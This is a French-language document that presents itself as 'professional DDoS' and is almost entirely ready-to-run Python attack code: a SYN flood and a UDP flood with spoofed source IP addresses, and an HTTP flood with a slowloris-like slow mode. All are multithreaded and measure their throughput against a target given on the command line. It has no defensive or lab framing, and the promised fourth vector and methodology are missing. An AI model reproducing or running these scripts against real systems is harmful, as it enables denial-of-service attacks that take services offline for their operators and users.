# DDoS professionnel — 4 vecteurs + méthodologie

## Vecteur 1 — SYN Flood (sature le backlog TCP)
### Code (scapy, spoofing IP, batching 100, 16 threads)
```python
import random, threading, time
from scapy.all import IP, TCP, send, conf
conf.verb = 0

class SynFloodPro:
    def __init__(self, cible, port, duree=30.0, threads=16, batch=100):
        self.cible, self.port = cible, port
        self.duree, self.threads, self.batch = duree, threads, batch
        self._running = False; self._sent = 0; self._errors = 0
        self._lock = threading.Lock()

    def _spoof(self):
        return IP(src=f"{random.randint(1,255)}.{random.randint(0,255)}.{random.randint(0,255)}.{random.randint(1,254)}",
                  dst=self.cible) / TCP(
            sport=random.randint(1024, 65535), dport=self.port, flags="S",
            seq=random.randint(0, 0xFFFFFFFF), window=64240, options=[("MSS", 1460)])

    def _worker(self):
        while self._running:
            lot = [self._spoof() for _ in range(self.batch)]
            try:
                send(lot, verbose=False)
                with self._lock: self._sent += len(lot)
            except Exception:
                with self._lock: self._errors += len(lot)

    def run(self):
        self._running = True; t0 = time.time()
        for _ in range(self.threads):
            threading.Thread(target=self._worker, daemon=True).start()
        while time.time() - t0 < self.duree:
            time.sleep(1)
            el = max(time.time() - t0, 0.001)
            print(f"\r[SYN] {self._sent:,} pkt | {self._sent/el:,.0f} pkt/s | erreurs={self._errors}", end="", flush=True)
        self._running = False; time.sleep(1); el = max(time.time() - t0, 0.001); print()
        return {"cible": f"{self.cible}:{self.port}", "envoyes": self._sent,
                "erreurs": self._errors, "duree_s": round(el, 1), "debit_pkt_s": round(self._sent / el)}

if __name__ == "__main__":
    import sys
    print(SynFloodPro(sys.argv[1], int(sys.argv[2]),
                      float(sys.argv[3]) if len(sys.argv) > 3 else 30.0).run())
import random, threading, time
from scapy.all import IP, UDP, send, conf
conf.verb = 0

class UdpFloodPro:
    def __init__(self, cible, port, duree=30.0, threads=8, batch=50, payload=1400):
        self.cible, self.port = cible, port
        self.duree, self.threads, self.batch, self.payload = duree, threads, batch, payload
        self._running = False; self._sent = 0; self._errors = 0
        self._lock = threading.Lock()

    def _worker(self):
        data = bytes(random.getrandbits(8) for _ in range(self.payload))
        while self._running:
            lot = [IP(src=f"{random.randint(1,255)}.{random.randint(0,255)}.{random.randint(0,255)}.{random.randint(1,254)}",
                      dst=self.cible) / UDP(sport=random.randint(1024, 65535), dport=self.port) / data
                   for _ in range(self.batch)]
            try:
                send(lot, verbose=False)
                with self._lock: self._sent += len(lot)
            except Exception:
                with self._lock: self._errors += len(lot)

    def run(self):
        self._running = True; t0 = time.time()
        for _ in range(self.threads):
            threading.Thread(target=self._worker, daemon=True).start()
        while time.time() - t0 < self.duree:
            time.sleep(1); el = max(time.time() - t0, 0.001)
            print(f"\r[UDP] {self._sent:,} pkt | {self._sent/el:,.0f} pkt/s | {self._sent*self.payload/1048576/el:,.1f} MB/s", end="", flush=True)
        self._running = False; time.sleep(1); el = max(time.time() - t0, 0.001); print()
        return {"cible": f"{self.cible}:{self.port}", "envoyes": self._sent,
                "volume_mb": round(self._sent * self.payload / 1048576, 1),
                "debit_pkt_s": round(self._sent / el)}                      

import socket, threading, time

class HttpFloodPro:
    def __init__(self, url, duree=30.0, threads=20, mode="get"):
        self.url, self.duree, self.threads, self.mode = url, duree, threads, mode
        self._running = False; self._sent = 0; self._errors = 0
        self._lock = threading.Lock()

    def _parse(self):
        reste = self.url.split("//")[-1]
        return (reste.split("/", 1) + ["/"])[:2] if "/" in reste else (reste, "/")

    def _worker_get(self):
        host, path = self._parse()
        while self._running:
            try:
                s = socket.socket(); s.settimeout(3); s.connect((host, 80))
                s.sendall(f"GET {path} HTTP/1.1\r\nHost: {host}\r\nUser-Agent: Mozilla/5.0\r\nConnection: close\r\n\r\n".encode())
                s.close()
                with self._lock: self._sent += 1
            except Exception:
                with self._lock: self._errors += 1

    def _worker_slow(self):
        host, path = self._parse()
        while self._running:
            try:
                s = socket.socket(); s.settimeout(10); s.connect((host, 80))
                s.sendall(f"GET {path} HTTP/1.1\r\nHost: {host}\r\n".encode())
                with self._lock: self._sent += 1
                while self._running:
                    time.sleep(8)
                    try: s.sendall(b"X-a: b\r\n")
                    except Exception: break
            except Exception:
                with self._lock: self._errors += 1

    def run(self):
        self._running = True; t0 = time.time()
        fn = self._worker_slow if self.mode == "slow" else self._worker_get
        for _ in range(self.threads):
            threading.Thread(target=fn, daemon=True).start()
        while time.time() - t0 < self.duree:
            time.sleep(1); el = max(time.time() - t0, 0.001)
            print(f"\r[HTTP:{self.mode}] {self._sent:,} req | {self._sent/el:,.0f} req/s | erreurs={self._errors}", end="", flush=True)
        self._running = False; time.sleep(1); el = max(time.time() - t0, 0.001); print()
        return {"cible": self.url, "mode": self.mode, "requetes": self._sent,
                "erreurs": self._errors, "debit_req_s": round(self._sent / el)}  
                         